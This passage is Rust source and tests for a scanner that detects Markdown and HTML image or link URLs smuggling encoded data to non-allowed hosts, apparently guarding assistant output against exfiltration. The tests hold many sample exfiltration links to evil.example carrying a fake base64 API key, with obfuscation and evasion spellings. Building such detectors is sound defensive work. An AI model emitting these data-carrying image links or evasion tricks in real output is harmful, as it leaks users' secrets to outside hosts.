            "bsol" => '\\',
            "rsqb" | "rbrack" => ']',
            "Hat" => '^',
            "lowbar" | "UnderBar" => '_',
            "grave" | "DiacriticalGrave" => '`',
            "lcub" | "lbrace" => '{',
            "verbar" | "vert" | "VerticalLine" => '|',
            "rcub" | "rbrace" => '}',
            _ => return None,
        }
    };
    Some((c, semi + 1))
}

/// The bytes of URL `s` as the URL parser reads them: surrounding whitespace and leading C0 controls trimmed,
/// tabs and line breaks removed.
fn url_bytes(s: &str) -> Vec<u8> {
    s.trim()
        .trim_start_matches(|c: char| c <= ' ')
        .bytes()
        .filter(|&b| !matches!(b, b'\t' | b'\n' | b'\r'))
        .collect()
}

/// Whether the authority of URL `s` (after its scheme, if any, and the slashes that follow) ends in `s`: a
/// `/`, `\`, `?` or `#` follows it.
fn authority_ends(s: &str) -> bool {
    let b = url_bytes(s);
    let scheme = b.iter().position(|&c| c == b':').filter(|&i| {
        i > 0
            && b[0].is_ascii_alphabetic()
            && b[1..i]
                .iter()
                .all(|&c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'-' | b'.'))
    });
    let mut rest = &b[scheme.map_or(0, |i| i + 1)..];
    while let [b'/' | b'\\', tail @ ..] = rest {
        rest = tail;
    }
    rest.iter()
        .any(|&c| matches!(c, b'/' | b'\\' | b'?' | b'#'))
}

/// Drop an incomplete trailing character reference (or odd trailing backslash in markdown) caused by
/// slicing a cut URL at `CUT_HEAD` bytes.
fn strip_cut_tail(head: &str, syntax: Syntax) -> &str {
    let mut s = head;
    if syntax == Syntax::Markdown {
        let trailing_bs = s.bytes().rev().take_while(|&b| b == b'\\').count();
        if trailing_bs & 1 == 1 {
            s = &s[..s.len() - 1];
        }
    }
    let start = s.len().saturating_sub(34);
    if let Some(rel) = s.as_bytes()[start..].iter().rposition(|&b| b == b'&') {
        let amp = start + rel;
        let tail = &s[amp + 1..];
        let incomplete = if let Some(num) = tail.strip_prefix('#') {
            if let Some(hex) = num.strip_prefix(['x', 'X']) {
                hex.bytes().all(|b| b.is_ascii_hexdigit())
            } else {
                num.bytes().all(|b| b.is_ascii_digit())
            }
        } else {
            tail.bytes().all(|b| b.is_ascii_alphabetic())
        };
        if incomplete {
            return &s[..amp];
        }
    }
    s
}

/// Whether URL `s` has an http or https scheme, or is scheme-relative (read as https).
fn http_like(s: &str) -> bool {
    let b = url_bytes(s);
    let lead = |p: &[u8]| b.get(..p.len()).is_some_and(|h| h.eq_ignore_ascii_case(p));
    matches!(b.as_slice(), [b'/' | b'\\', b'/' | b'\\', ..])
        || lead(&b"http:"[..])
        || lead(&b"https:"[..])
}

/// Whether a truncated URL prefix `s` is already `http_like` OR could still become an http(s) /
/// scheme-relative URL after the `CUT_HEAD` cut (for example when leading or embedded whitespace/control
/// character references pad out the head).
fn http_like_or_prefix(s: &str) -> bool {
    let b = url_bytes(s);
    if b.is_empty() {
        return true;
    }
    let prefix_or_lead = |p: &[u8]| {
        let n = b.len().min(p.len());
        b[..n].eq_ignore_ascii_case(&p[..n])
    };
    matches!(b.as_slice(), [b'/' | b'\\'] | [b'/' | b'\\', b'/' | b'\\', ..])
        || prefix_or_lead(&b"http:"[..])
        || prefix_or_lead(&b"https:"[..])
}

/// Whether the URL is an absolute http(s) URL that carries data, and its host is not allowed. A `truncated`
/// URL (longer than this module reads) carries data by its length alone.
fn suspicious(raw: &str, allow: &[String], truncated: bool) -> bool {
    // Leading C0 controls and spaces go first, as the URL parser drops them before it reads the scheme.
    let raw = raw.trim().trim_start_matches(|c: char| c <= ' ');
    // Scheme-relative: two slashes or backslashes (a browser reads `\` as `/` in an http(s) URL), with any
    // tab or line break between them removed, as the URL parser does.
    let mut lead = raw.bytes().filter(|&b| !matches!(b, b'\t' | b'\n' | b'\r'));
    let relative = matches!(
        (lead.next(), lead.next()),
        (Some(b'/' | b'\\'), Some(b'/' | b'\\'))
    );
    let owned;
    let s = if relative {
        owned = format!("https:{raw}");
        owned.as_str()
    } else {
        raw
    };
    let Ok(u) = Url::parse(s) else {
        return false;
    };
    if u.scheme() != "http" && u.scheme() != "https" {
        return false;
    }
    let Some(host) = u.host_str() else {
        return false;
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if allow.iter().any(|a| {
        host == *a
            || (host.len() > a.len()
                && host.ends_with(a.as_str())
                && host.as_bytes()[host.len() - a.len() - 1] == b'.')
    }) {
        return false;
    }
    if truncated {
        return true;
    }
    if let Some(url::Host::Domain(d)) = u.host() {
        if d.split('.').any(|l| l.len() >= 40 || datalike(l, 32)) {
            return true;
        }
    }
    let mut n = 0usize;
    for (k, v) in u.query_pairs() {
        n += 1;
        if value_suspicious(&v) || datalike(&k, 24) {
            return true;
        }
    }
    if n >= MAX_PARAMS || u.query().map_or(0, str::len) >= MAX_QUERY {
        return true;
    }
    if let Some(f) = u.fragment() {
        if f.len() >= 48 || datalike(f, 24) {
            return true;
        }
    }
    if let Some(segs) = u.path_segments() {
        for seg in segs {
            let core = match seg.rfind('.') {
                Some(p) if seg.len() - p <= 6 => &seg[..p],
                _ => seg,
            };
            if datalike(core, 32) {
                return true;
            }
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::{Direction, SpanKind};

    const DATA: &str = "https://evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    fn run(allow: &[&str], text: &[u8]) -> Vec<(String, usize, usize)> {
        let inst = Instance {
            allow: allow.iter().map(|s| (*s).to_owned()).collect(),
        };
        let cx = ScanCx {
            kind: SpanKind::Assistant,
            direction: Direction::Output,
            path: "/",
            history: false,
            meta: false,
            decoded: text,
            continued: false,
        };
        let mut out = Vec::new();
        inst.scan(text, &cx, &mut out);
        out.into_iter()
            .map(|f| (f.variant, f.start, f.end))
            .collect()
    }

    #[test]
    fn r1_invalid_utf8_elsewhere_does_not_hide_an_image() {
        let img = format!("![x]({DATA})");
        let mut t = b"bad \xff byte ".to_vec();
        let at = t.len();
        t.extend_from_slice(img.as_bytes());
        t.extend_from_slice(b" cut \xe2\x82");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), at, at + img.len())]);
    }

    #[test]
    fn r1_long_alt_text_does_not_hide_an_image() {
        let img = format!("![{}]({DATA})", "a".repeat(400));
        let f = run(&[], img.as_bytes());
        assert_eq!(f, vec![("image".to_owned(), 0, img.len())]);
    }

    #[test]
    fn r1_overlong_destination_is_reported_not_skipped() {
        let img = format!("![x](https://evil.example/{})", "a".repeat(MAX_URL + 100));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
        // An allowed host stays allowed even when cut.
        assert!(run(&["evil.example"], img.as_bytes()).is_empty());
    }

    #[test]
    fn r1_overlong_title_does_not_hide_an_image() {
        let img = format!("![x]({DATA} \"{}\")", "t".repeat(MAX_TITLE + 10));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
    }

    #[test]
    fn r1_long_img_tag_and_autolink_are_read() {
        let tag = format!("<img alt=\"{}\" src=\"{DATA}\">", "a".repeat(5000));
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let link = format!("<{DATA}&z={}>", "b".repeat(5000));
        assert_eq!(
            run(&[], link.as_bytes()),
            vec![("link".to_owned(), 0, link.len())]
        );
    }

    #[test]
    fn r1_apostrophe_in_unquoted_value_does_not_hide_an_img_tag() {
        let tag = format!("<img src=\"{DATA}\" alt=it's>");
        let t = format!("{tag} and more text");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
    }

    #[test]
    fn r1_character_references_are_decoded() {
        let tag =
            "<img src=\"https&#58;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY\">";
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let img = "![x](&#104;ttps&colon;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![("image".to_owned(), 0, img.len())]
        );
        assert_eq!(
            decode_refs("a&amp;b&#x3A;&bogus;&", Syntax::Markdown),
            "a&b:&bogus;&"
        );
    }

    #[test]
    fn r1_allow_hosts_are_idna_normalised() {
        let p = serde_json::json!({"allow_hosts": ["Bücher.de.", "*.cdn.example"]});
        let allow = parse_allow("g", &p).unwrap();
        assert_eq!(allow, vec!["xn--bcher-kva.de", "cdn.example"]);
        let img = "![x](https://bücher.de/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        let refs: Vec<&str> = allow.iter().map(String::as_str).collect();
        assert!(run(&refs, img.as_bytes()).is_empty());
        assert!(parse_allow("g", &serde_json::json!({"allow_hosts": ["a?b"]})).is_err());
    }

    const B64: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    #[test]
    fn r1rev_quote_inside_an_unquoted_value_or_name_does_not_hide_img_tags() {
        // A quote inside an unquoted value is an ordinary character: the tag ends at `>`, and the next
        // tag is still read.
        let first = format!("<img src=https://evil.example/p.png?d='{B64}{B64}>");
        let second = format!("<img src=\"{DATA}\">");
        let t = format!("{first} text {second}");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![
                ("html_img".to_owned(), 0, first.len()),
                ("html_img".to_owned(), first.len() + 6, t.len()),
            ]
        );
        // A quote after a second `=` in an unquoted value, or in an attribute name that starts with `=`.
        for tag in [
            format!("<img alt=a=\" src={DATA}>"),
            format!("<img =' src={DATA}>"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
    }

    #[test]
    fn r1rev_numeric_references_without_semicolon_are_decoded_in_img_src() {
        for src in [
            format!("https&#58//evil.example/p.png?d={B64}"),
            format!("https&#x3A//evil.example/p.png?d={B64}"),
            format!("&#104ttps://evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        assert_eq!(
            decode_refs("https&#58//x&#x3A;y&#;", Syntax::Html),
            "https://x:y&#;"
        );
        // Markdown destinations still need the `;` (CommonMark).
        assert_eq!(
            decode_refs("https&#58//x", Syntax::Markdown),
            "https&#58//x"
        );
    }

    #[test]
    fn r1rev_invalid_byte_in_img_src_or_definition_keeps_the_url_before_it() {
        let mut tag = format!("<img src=\"https://evil.example/p.png?d={B64}&n=caf").into_bytes();
        tag.extend_from_slice(b"\xe9\">");
        assert_eq!(run(&[], &tag), vec![("html_img".to_owned(), 0, tag.len())]);
        // The invalid byte is read as U+FFFD; it sits in its own parameter, as in the tag above.
        let mut t = format!("![c][1]\n[1]: https://evil.example/c.png?d={B64}&n=caf").into_bytes();
        t.extend_from_slice(b"\xe9\n");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), 0, 7)]);
    }

    /// The work counted while scanning `text` (no allowed hosts), and the findings.
    fn work_of(text: &[u8]) -> (usize, Vec<(String, usize, usize)>) {
        WORK.with(|w| w.set(0));
        let f = run(&[], text);
        (WORK.with(|w| w.get()), f)
    }

    #[test]
    fn r2_form_feed_separates_img_attributes() {
        for tag in [
            format!("<img\x0csrc=\"{DATA}\">"),
            format!("<img\x0calt=\">\"\x0csrc=\"{DATA}\">"),
            format!("<img alt=x\x0csrc=\"{DATA}\">"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag:?}"
            );
        }
    }

    #[test]
    fn r2_backslash_escapes_in_markdown_destinations_are_decoded() {
        // A renderer fetches https://cdn.example.com.evil.net/, not the allowed cdn.example.com.
        let img = format!("![x](https://cdn.example.com\\.evil.net/p.png?d={B64})");
        assert_eq!(
            run(&["cdn.example.com"], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
        let t = format!("![x][1]\n\n[1]: https://cdn.example.com\\.evil.net/p.png?d={B64}");
        assert_eq!(
            run(&["cdn.example.com"], t.as_bytes()),
            vec![(IMAGE.to_owned(), 0, 7)]
        );
        assert_eq!(
            decode_refs("a\\.b\\x\\&amp;", Syntax::Markdown),
            "a.b\\x&amp;"
        );
        // Not in an autolink or an HTML attribute.
        assert_eq!(decode_refs("a\\.b", Syntax::Autolink), "a\\.b");
        assert_eq!(decode_refs("a\\.b", Syntax::Html), "a\\.b");
    }

    #[test]
    fn r2_scheme_relative_spellings_are_checked() {
        for src in [
            format!("/&#9;/evil.example/p.png?d={B64}"),
            format!("/\\evil.example/p.png?d={B64}"),
            format!("\\\\evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        let img = format!("![x](/\\evil.example/p.png?d={B64})");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
        // A relative path still is not.
        let img = format!("![x](/img/a.png?d={B64})");
        assert!(run(&[], img.as_bytes()).is_empty());
    }

    #[test]
    fn r2_definitions_on_the_next_line_or_in_a_container_are_read() {
        for t in [
            format!("![x][1]\n\n[1]:\n{DATA}"),
            format!("![x][1]\n\n> [1]: {DATA}"),
            format!("![x][1]\n\n> [1]:\n> {DATA}"),
            format!("![x][1]\n\n- [1]: {DATA}"),
            format!("![x][1]\n\n1. [1]: {DATA}"),
        ] {
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 7)],
                "{t:?}"
            );
        }
    }

    #[test]
    fn r2_srcset_urls_are_checked() {
        for tag in [
            format!("<img srcset=\"{DATA} 1x\">"),
            format!("<img src=\"/local.png\" srcset=\"https://example.com/a.png 1x, {DATA} 2x\">"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        let benign = b"<img srcset=\"https://example.com/a.png 1x, https://example.com/b.png 2x\">";
        assert!(run(&[], benign).is_empty());
    }

    #[test]
    fn r2_angle_bracket_destination_is_not_also_an_autolink() {
        let img = format!("![a](<{DATA}>)");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
    }

    #[test]
    fn r2_nested_image_labels_take_linear_work() {
        // Every `![` pairs with a `]` followed by `]`: each is a shortcut reference whose label holds the
        // rest of the nest. Only bracket-free labels are normalised.
        let mut t = "![".repeat(2000);
        t.push_str(&"]".repeat(2000));
        t.push_str("\n[a]: https://example.com/a.png\n");
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r2_overlapping_destinations_take_linear_work() {
        // Every `[](` starts a destination that runs to the same space.
        let mut t = "[](".repeat(1000);
        t.push_str(" x");
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
        // Every destination stops at the same long run of spaces.
        let mut t = "[](a".repeat(500);
        t.push_str(&" ".repeat(5000));
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r2_definition_url_is_judged_once_and_cut() {
        // A 5000-byte definition URL is cut at MAX_URL (carrying data by its length) and judged once, not
        // once per reference.
        let mut t = format!("[r]: https://h.example/{}\n", "a".repeat(5000));
        t.push_str(&"![a][r]".repeat(2000));
        let (work, f) = work_of(t.as_bytes());
        assert_eq!(f.len(), 2000);
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r3_escaped_delimiter_in_a_title_does_not_end_it() {
        for img in [
            format!("![x]({DATA} \"a\\\" b\")"),
            format!("![x]({DATA} 'a\\' b')"),
            format!("![x]({DATA} (a\\) b))"),
        ] {
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
    }

    #[test]
    fn r3_escaped_angle_in_an_angle_destination_does_not_end_it() {
        let img = format!("![x](<https://evil.example/p.png?n=a\\>b&d={B64}>)");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
    }

    #[test]
    fn r3_failed_inline_destination_falls_back_to_a_shortcut_reference() {
        for t in [
            format!("![x](a b)\n\n[x]: {DATA}"),
            format!("![x][\n\n[x]: {DATA}"),
        ] {
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 4)],
                "{t:?}"
            );
        }
        // A full reference with an undefined label is not a shortcut reference (CommonMark).
        let t = format!("![x][nodef]\n\n[x]: {DATA}");
        assert!(run(&[], t.as_bytes()).is_empty());
    }

    #[test]
    fn r3_named_tab_and_newline_references_are_decoded() {
        for src in [
            format!("htt&Tab;ps://evil.example/p.png?d={B64}"),
            format!("ht&NewLine;tps://evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
            let img = format!("![x]({src})");
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
        assert_eq!(
            decode_refs("a&lowbar;b&comma;c&excl;&Bogus;", Syntax::Markdown),
            "a_b,c!&Bogus;"
        );
    }

    #[test]
    fn r3_image_start_tag_is_read_as_img() {
        let tag = format!("<image src=\"{DATA}\">");
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![(HTML_IMG.to_owned(), 0, tag.len())]
        );
        assert!(run(&[], b"<imagery src=\"x\">").is_empty());
    }

    #[test]
    fn r3_data_after_an_invalid_byte_is_checked() {
        let mut img = b"![x](https://evil.example/p.png?n=\xff&d=".to_vec();
        img.extend_from_slice(format!("{B64})").as_bytes());
        assert_eq!(run(&[], &img), vec![(IMAGE.to_owned(), 0, img.len())]);
        let mut tag = b"<img src=\"https://evil.example/p.png?n=\xff&d=".to_vec();
        tag.extend_from_slice(format!("{B64}\">").as_bytes());
        assert_eq!(run(&[], &tag), vec![(HTML_IMG.to_owned(), 0, tag.len())]);
        let mut t = b"![c][1]\n[1]: https://evil.example/c.png?n=\xff&d=".to_vec();
        t.extend_from_slice(format!("{B64}\n").as_bytes());
        assert_eq!(run(&[], &t), vec![(IMAGE.to_owned(), 0, 7)]);
    }

    #[test]
    fn r4_overlapping_cut_destinations_read_only_their_head() {
        // Every `[](&` starts a destination with no space or `)` that runs past MAX_URL, so each is cut. Each
        // is judged by its head, not decoded and parsed over MAX_URL bytes.
        let t = "[](&".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        // Cut http destinations are still reported, each judged by its head.
        let t = "[](http://a/".repeat(1000);
        let (work, f) = work_of(t.as_bytes());
        assert!(!f.is_empty());
        assert!(f.iter().all(|(v, _, _)| v == LINK));
        assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        // An authority longer than the head: judged by its scheme.
        let img = format!(
            "![x](https://{}.example/{})",
            "a".repeat(400),
            "b".repeat(MAX_URL)
        );
        assert_eq!(run(&[], img.as_bytes()).len(), 1);
        let img = format!(
            "![x](ftp://{}.example/{})",
            "a".repeat(400),
            "b".repeat(MAX_URL)
        );
        assert!(run(&[], img.as_bytes()).is_empty());
    }

    #[test]
    fn r5_leading_control_before_a_scheme_relative_src_is_dropped() {
        let tag = format!("<img src=\"\u{1}//evil.example/c?d={B64}\">");
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![(HTML_IMG.to_owned(), 0, tag.len())]
        );
    }

    #[test]
    fn r5_reference_labels_match_by_unicode_case_fold() {
        for (def, reference) in [("SS", "ß"), ("ss", "ẞ"), ("ασ", "ας"), ("ΑΣ", "ας")] {
            let img = format!("![x][{reference}]");
            let t = format!("{img}\n\n[{def}]: {DATA}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{t}"
            );
        }
        assert_eq!(norm_label("ı I".as_bytes()), "ı i");
    }

    #[test]
    fn r6_fqdn_allow_host_matches_a_trailing_dot_url() {
        const D: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";
        let plain = format!("![x](https://cdn.example.com/p.png?d={D})");
        let dotted = format!("![x](https://cdn.example.com./p.png?d={D})");
        let other = format!("![x](https://evil.example./p.png?d={D})");
        assert!(run(&["cdn.example.com"], plain.as_bytes()).is_empty());
        assert_eq!(run(&["cdn.example.com"], other.as_bytes()).len(), 1);
        assert!(run(&["cdn.example.com"], dotted.as_bytes()).is_empty());
    }

    #[test]
    fn r6_signed_numeric_reference_is_not_decoded() {
        const D: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";
        let ok = format!("![x](&#104;ttps://evil.example/p.png?d={D})");
        let signed = format!("![x](&#+104;ttps://evil.example/p.png?d={D})");
        let signed_hex = format!("![x](&#x+68;ttps://evil.example/p.png?d={D})");
        assert_eq!(run(&[], ok.as_bytes()).len(), 1);
        assert!(run(&[], signed.as_bytes()).is_empty());
        assert!(run(&[], signed_hex.as_bytes()).is_empty());
    }

    #[test]
    fn overlapping_unterminated_titles_are_linear_work() {
        let t = "[](a (".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());

        let t = "[](a \"".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r7_cut_destination_padding_character_references_do_not_bypass_detection() {
        let tail = "a".repeat(MAX_URL + 100);
        for prefix in [
            "&#9;".repeat(70),
            "&#1;".repeat(70),
            "&Tab;".repeat(60),
            "&NewLine;".repeat(35),
            format!("{}htt", "&Tab;".repeat(51)),
        ] {
            let bare = format!("![x]({prefix}https://evil.example/{tail})");
            assert_eq!(run(&[], bare.as_bytes()).len(), 1, "bare {prefix:?}");
            let angled = format!("![x](<{prefix}https://evil.example/{tail}>)");
            assert_eq!(run(&[], angled.as_bytes()).len(), 1, "angled {prefix:?}");
        }
        // Padding embedded inside the scheme itself.
        let split_scheme = format!("![x](h{}ttps://evil.example/{tail})", "&#9;".repeat(70));
        assert_eq!(run(&[], split_scheme.as_bytes()).len(), 1);
        // Long relative path is still not reported.
        let rel = format!("![x](/assets/{tail})");
        assert!(run(&[], rel.as_bytes()).is_empty());
    }

    #[test]
    fn img_tag_in_an_angle_destination_is_still_read() {
        let t = format!("`[x`](<img src=\"{DATA}\">)");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(HTML_IMG.to_owned(), 6, t.len() - 1)]
        );
    }

    #[test]
    fn literal_img_tag_does_not_hide_a_later_one() {
        let real = format!("<img src=\"{DATA}\">");
        for decoy in [
            "<img alt='\n\n",
            "<img alt=\"\n \t\n",
            "`<img a=\"` ",
            "\\<img a=\"",
            "<!-- <img a=\" --> ",
            "<img alt=\"\n***\n",
            "```\n<img a=\"\n```\n",
            "<a title='<img a=\"'> ",
            // Not a tag to CommonMark: nothing separates the attributes after `a`.
            "<img a=\"",
        ] {
            let t = format!("{decoy}{real}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(HTML_IMG.to_owned(), decoy.len(), t.len())],
                "{decoy:?}"
            );
        }
        // The same when the decoy would be a well-formed tag, with the real one inside its value.
        for decoy in [
            "<img a='\n***\n",
            "<img a='\n- ",
            "<img a='\n<div>\n",
            "# <img a='\n",
            "- # <img a='\n",
            "```\n<img a='\n```\n",
            "> ```\n> <img a='\n",
            "- ~~~\n  <img a='\n",
            "<a title=\"<img a='\"> ",
        ] {
            let t = format!("{decoy}{real} '>");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(HTML_IMG.to_owned(), decoy.len(), decoy.len() + real.len())],
                "{decoy:?}"
            );
        }
        // A decoy that is text for one reason does not hide a tag that looks like text for another: here the
        // comment is in an HTML block, where the rule does not end the second tag.
        let lead = "<div><!-- <img a=\" -->";
        let t = format!("{lead}<img src=\"{DATA}\"\n***\n>");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(HTML_IMG.to_owned(), lead.len(), t.len())]
        );
        // An img tag inside the attribute value of a live tag is still part of that tag.
        for t in [
            format!("<img alt='{real}'>"),
            format!("<img alt='a\n{real}'>"),
            format!("<img\n  alt = '{real}' b=c d />"),
        ] {
            assert!(run(&[], t.as_bytes()).is_empty(), "{t:?}");
        }
    }

    #[test]
    fn bracket_in_a_code_span_does_not_end_the_image_text() {
        for img in [
            format!("![`]`]({DATA})"),
            format!("![a `]` b]({DATA})"),
            format!("![``]`]``]({DATA})"),
            format!("![\\``]`]({DATA})"),
        ] {
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
        // The full reference form.
        let t = format!("![`]`][1]\n\n[1]: {DATA}");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 9)]);
        // A backtick in an earlier block opens no code span here.
        for lead in [
            "a ` b\n\n",
            "a ` b\n# ",
            "a ` b\n- ",
            "> a ` b\n>\n> ",
            "# a ` b\n",
        ] {
            let t = format!("{lead}![`]`]({DATA})");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), lead.len(), t.len())],
                "{lead:?}"
            );
        }
        // An image that a code span swallows is still found by the plain pairing.
        let t = format!("`![a]({DATA})`");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(IMAGE.to_owned(), 1, t.len() - 1)]
        );
    }

    #[test]
    fn backslash_before_whitespace_ends_a_destination() {
        for (img, rest) in [
            (format!("![x]({DATA}\\ \"a b\")"), ""),
            (format!("![x]({DATA}\\ \"(\")"), " end"),
            (format!("![x]({DATA}\\\n\"a b\")"), ""),
        ] {
            let t = format!("{img}{rest}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{t:?}"
            );
        }
    }

    #[test]
    fn definition_label_may_span_lines() {
        for def in [
            "[a\nb]: ",
            "[a\r\nb]: ",
            "[\na b\n]: ",
            "> [a\n> b]: ",
            "[z\n[a\nb]: ",
        ] {
            let t = format!("![x][a b]\n\n{def}{DATA}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 9)],
                "{def:?}"
            );
        }
        for def in ["[a\n\nb]: ", "[a\n \nb]: "] {
            let t = format!("![x][a b]\n\n{def}{DATA}");
            assert!(run(&[], t.as_bytes()).is_empty(), "{def:?}");
        }
    }

    #[test]
    fn escaped_angle_in_a_definition_does_not_end_it() {
        let t = format!("![x][1]\n\n[1]: <https://evil.example/p.png?n=a\\>b&d={B64}>");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 7)]);
    }

    #[test]
    fn decoy_definition_does_not_shadow_a_data_carrying_one() {
        let t = format!("![x][1]\n\n[1]: https://ok.example/a junk text\n\n[1]: {DATA}");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 7)]);
        let fence = "```\n[1]: https://example.com/ok.png\n```\n\n";
        let t = format!("{fence}![x][1]\n\n[1]: {DATA}");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(IMAGE.to_owned(), fence.len(), fence.len() + 7)]
        );
    }

    #[test]
    fn data_in_the_url_user_information_is_reported() {
        for link in [
            format!("[x](https://{B64}@evil.example/p)"),
            format!("[x](https://u:{B64}@evil.example/p)"),
            format!("[x](https://%63{}@evil.example/p)", &B64[1..]),
        ] {
            assert_eq!(
                run(&[], link.as_bytes()),
                vec![(LINK.to_owned(), 0, link.len())],
                "{link}"
            );
        }
        assert!(run(&[], b"[x](https://user@example.com/p)").is_empty());
        assert!(run(&[], b"[x](https://user:pass@example.com/p)").is_empty());
    }
}
